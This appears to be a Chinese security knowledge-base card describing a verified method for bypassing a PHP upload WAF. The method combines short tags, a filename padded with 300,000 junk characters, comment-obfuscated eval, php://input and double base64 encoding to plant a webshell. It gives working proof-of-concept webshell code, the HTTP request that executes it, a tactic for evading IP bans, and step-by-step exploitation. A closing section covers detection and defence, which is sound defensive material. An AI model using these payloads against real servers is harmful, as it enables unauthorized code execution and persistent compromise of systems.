---
id: web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput
title: 上传内容 WAF 组合绕过：<? 短标签 + filename 塞 30 万垃圾字符 + 注释打断 eval( + php://input + 双层 base64 落地加密 webshell
type: scenario
domain: web
path: web/generic/file-upload
technique: upload-content-waf-shorttag-junkfilename-comment-eval-phpinput-base64
tags:
- php
- file-upload
- waf-bypass
- webshell
- short-tag
- comment-obfuscation
- php-input
- base64
- multipart
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1007
  verified_at: '2026-11-22T22:52:15+08:00'
  notes: 已对照原文与全部 9 张图片核对：<? echo 1111; ?> 短标签执行、filename 30 万 1 垃圾数据后 1.d.php 落地（img02 响应文件名以 .php 结尾）、eval 注释混淆结构（img05/06：$c="base64_decode"、$b="file_get_contents"、$p=/*-...*/$b("php://input")...、eval(/*-...*/$c($p)...)）、php://input 小马、双层 base64 写马（img08 264 字节 base64 包）、POST cGhwaW5mbygp 执行 phpinfo（img07，Content-Length 12 与卡内 PoC 一致）、落地目录 .php 与大量 .z/.x 样本（img09）均与卡片一致；先传图片同内容保留原后缀、改内容后接受请求后缀（img01）亦与原文相符。封 IP 数小时、waiting 时 cancel 规避、无字母 shell 因括号匹配被拦、file_put_contents 直接写被拦再加一层 base64 等叙述均与原文一致。dedup 除自身外均为不同的加密马/短标签 assert/chr ASCII/junk padding 等 related 卡，非同链。原文未给 CMS/版本，未设 affected_versions。未执行任何 PoC
url: /docs/web/generic/file-upload/web-generic-file-upload-content-waf-shorttag-junkfilename-comment-eval-phpinput/
draft: false
kb_aliases:
- WAF 上传 webshell 绕过
- filename 垃圾数据绕 WAF
- 30万字符绕过上传检测
- <? 短标签绕过
- eval 注释混淆
- php://input 小马
- 双层 base64 绕 WAF
- 取消请求避免封 IP
---

## 一句话结论

后台存在任意文件上传，但内容型 WAF 拦 `<?php`、`*.php` 文件名、`eval`、`file_put_contents`、`$_GET/$_POST/$_SERVER` 并对命中请求封 IP 数小时；用四层变形组合可完整绕过：`<?` 短标签（环境开启 short_open_tag）+ 在 filename 里塞约 30 万个 `1` 的垃圾数据让 WAF 解析失效 + 在 `eval(` 参数前插入成对注释打断关键字匹配 + 用 `php://input` 读取原始请求体 + 双层 base64 编码执行代码，最终写入并连接加密 webshell。

## 原理

- **内容检测只看字面特征**：WAF 拦 `<?php` 但未拦 PHP 短标签 `<?`（`short_open_tag=On` 时有效），`<? echo 1111; ?>` 上传后访问即输出 `1111`，说明执行链路通。
- **filename 超长导致 WAF 失配**：在 `filename="<约 30 万个 1>1.d.php"` 中塞入超长垃圾字符后发包，响应返回落地名以 `.php` 结尾——WAF 对 filename 的长度/解析未做健壮处理（崩溃、截断或超时），后端 multipart 解析仍取到真实文件名并保留 `.php` 后缀。若目标对文件内容做图片头判别，则内容不能伪装成合法图片（本例内容与图片不同时才会保留请求后缀）。
- **注释打断 eval 调用特征**：直接写 `eval($p);` 被拦；把参数前后插入成对注释 `eval(/*-/*-*/$p/*-/*-*//*-/*-*//*-/*-*/);` 后放行——PHP 忽略注释，语义不变，而 WAF 的关键字/正则匹配（如 `eval\s*\(\s*\$`）被打断。
- **换变量来源避开超全局拦截**：`$_GET['x']`/`$_POST['x']`/`$_SERVER[...]` 形态被拦；改用 `file_get_contents("php://input")` 读取原始请求体，源码中不出现被拦的超全局下标。
- **函数名与载荷再编码**：`file_put_contents` 直接写被拦，踩到“函数名拼接”可用时用 `"file_"+"get_"+"contents"` 之类拆分；写文件语句整体套一层 base64 后仍被拦，再加一层 base64（即请求体是 base64 的“含 base64 载荷的代码”）即可通过；最终小马为 `eval(base64_decode(file_get_contents("php://input")))` 的注释混淆版，攻击者 POST base64 编码的 PHP 代码执行。
- **封禁规避**：WAF 命中后封 IP 数小时；作者发现请求进入 waiting（被 WAF 挂起审查）时立即 cancel 连接，不会触发封禁，从而可持续 fuzz。
- **为什么成立**：WAF 是字符串/正则层，PHP 解释器对短标签、注释、原始输入流、嵌套编码的语义与 WAF 的“字面理解”不一致；filename 超长则暴露 WAF 解析实现的资源/长度缺陷。后端上传逻辑只判断内容像不像图片来决定后缀，并未真正阻断脚本落地。

## 触发条件

- 已取得后台权限且存在任意文件上传点，上传目录可被 Web 访问并由 PHP 解析。
- 目标部署内容型 WAF（本例特征：拦 `<?php`、`eval`、`file_put_contents`、超全局下标；命中后封 IP 数小时；请求 hang 住等待审查）。
- PHP 开启 `short_open_tag`（`<?` 可用）；上传点根据内容/类型决定最终后缀，内容不是合法图片时保留请求的 `.php`。
- 攻击者可改 multipart 请求（Burp），并可取消挂起请求。

## 利用步骤

1. 弱口令/其它方式进入后台，找到上传点；先正常传图片，再改 filename 为 `.php`，观察响应中落地文件名的后缀变化（本例内容与图片一致时被强制保留图片后缀，改内容后才接受请求后缀）。
2. 探测过滤：`<?php` 被拦；改传 `<? echo 1111; ?>`，访问落盘文件输出 `1111`，确认短标签可用。
3. filename 绕过：在 `filename` 值中前置约 30 万个 `1`，后接 `1.d.php`，`Content-Type: image/jp`，发包；响应落地文件名以 `.php` 结尾。
4. 内容绕过：用注释混淆 eval：`$p=/*-/*-*/file_get_contents("php://input")/*-/*-*//*-/*-*//*-/*-*/; eval(/*-/*-*/$p/*-/*-*//*-/*-*//*-/*-*/);`；函数名需要时用字符串拼接规避（`$b="file_"+"get_"+"contents";`）。
5. 写 shell：把 `file_put_contents('1.php',base64_decode('<payload>'))` 作为 `php://input` 的请求体提交仍被拦，改为整段再套一层 base64（服务端先 `base64_decode` 再 eval），成功写入 `1.php`。
6. 访问 `1.php`，POST base64 编码的 `phpinfo();`，响应出现 phpinfo 即命令执行；随后换蚁剑等客户端连接（加密小马 POST base64 代码）。
7. 若 WAF 挂起请求（waiting），立即 cancel 连接避免触发封 IP，继续试探其它变形。

## PoC

短标签探测：

```php
<? echo 1111; ?>
```

注释混淆的加密小马（核心结构）：

```php
<?
$c="base64_decode";
$b="file_get_contents";
$p=/*-/*-*/$b("php://input")/*-/*-*//*-/*-*//*-/*-*/;
eval(/*-/*-*/$c($p)/*-/*-*//*-/*-*//*-/*-*/);
?>
```

请求（POST body 为 base64 的 PHP 代码，如 `cGhwaW5mbygp` 即 `phpinfo()`）：

```http
POST /uploads/2020/05/29/<hash>.php HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 12

cGhwaW5mbygp
```

响应返回 phpinfo 页面即执行成功。

filename 垃圾数据（示意，`1` 段长度按目标调整，原文约 30 万字符）：

```text
Content-Disposition: form-data; name="file"; filename="111111...(30万)...1111.d.php"
Content-Type: image/jp
```

## 变体与关联

- **filename 超长/垃圾填充族**：与 [[web-generic-file-upload-safedog4-content-disposition-junk-padding-waf-bypass]] 思路同源（超长垃圾数据使 WAF 取不到/看错 filename），但该卡是在 filename 前塞未知参数、针对安全狗 4.0；本卡是把垃圾塞进 filename 值本身并针对未具名内容 WAF。
- **短标签绕过内容检测**：[[web-generic-file-upload-php-shorttag-assert-foreach-content-waf-bypass]] 使用 `<?=`（恒可用）+ assert 拼接 + foreach 伪全局；本卡使用需要 `short_open_tag=On` 的 `<?` + 注释 eval + php://input，环境前提与载荷结构不同。
- **注释/参数填充绕过 eval 特征**：静态查杀方向见 [[web-php-rce-webshell-eval-assert-argument-padding-substr-evasion]]；本卡是运行时上传内容 WAF。
- **php://input 取参**：任何拦截 `$_GET/$_POST` 的 WAF 都可用 `php://input`、`$HTTP_RAW_POST_DATA`、`getallheaders()` 等替代变量来源；双层 base64 属于最简单的嵌套编码绕过。
- **封禁规避**：WAF 审查挂起时主动断开连接可能绕过“命中即封 IP”的计数逻辑；此行为依赖具体 WAF 实现，需在授权环境验证。

## 检测与防御

- **内容检测**：先归一化再匹配——把 `<?`/`<?=`/`<script language=php>` 视同 `<?php`，去除 PHP 注释后检测函数名与调用结构，识别 `php://input`、`$$`、变量函数、嵌套 `base64_decode`；对超长 filename（如 >1KB）与异常 multipart 头直接拒绝，而不是尽力解析。
- **上传处理**：服务端生成随机文件名与白名单后缀；按真实图片解码重编码，内容不符合直接丢弃；上传目录独立域名/对象存储且禁止脚本解析；移动文件时校验 `move_uploaded_file` 结果。
- **运行时**：`disable_functions` 禁用危险函数、开启 open_basedir；部署 RASP 监控 eval/变量函数与文件写入；PHP 升级并关闭 `short_open_tag`。
- **检测**：上传请求 filename 超长、含大量重复字符；内容含 `<?`、注释包裹的 `eval(`、`php://input`；落地目录新增 `.php` 且随后有异常 POST；同一来源大量挂起/主动断开的请求。
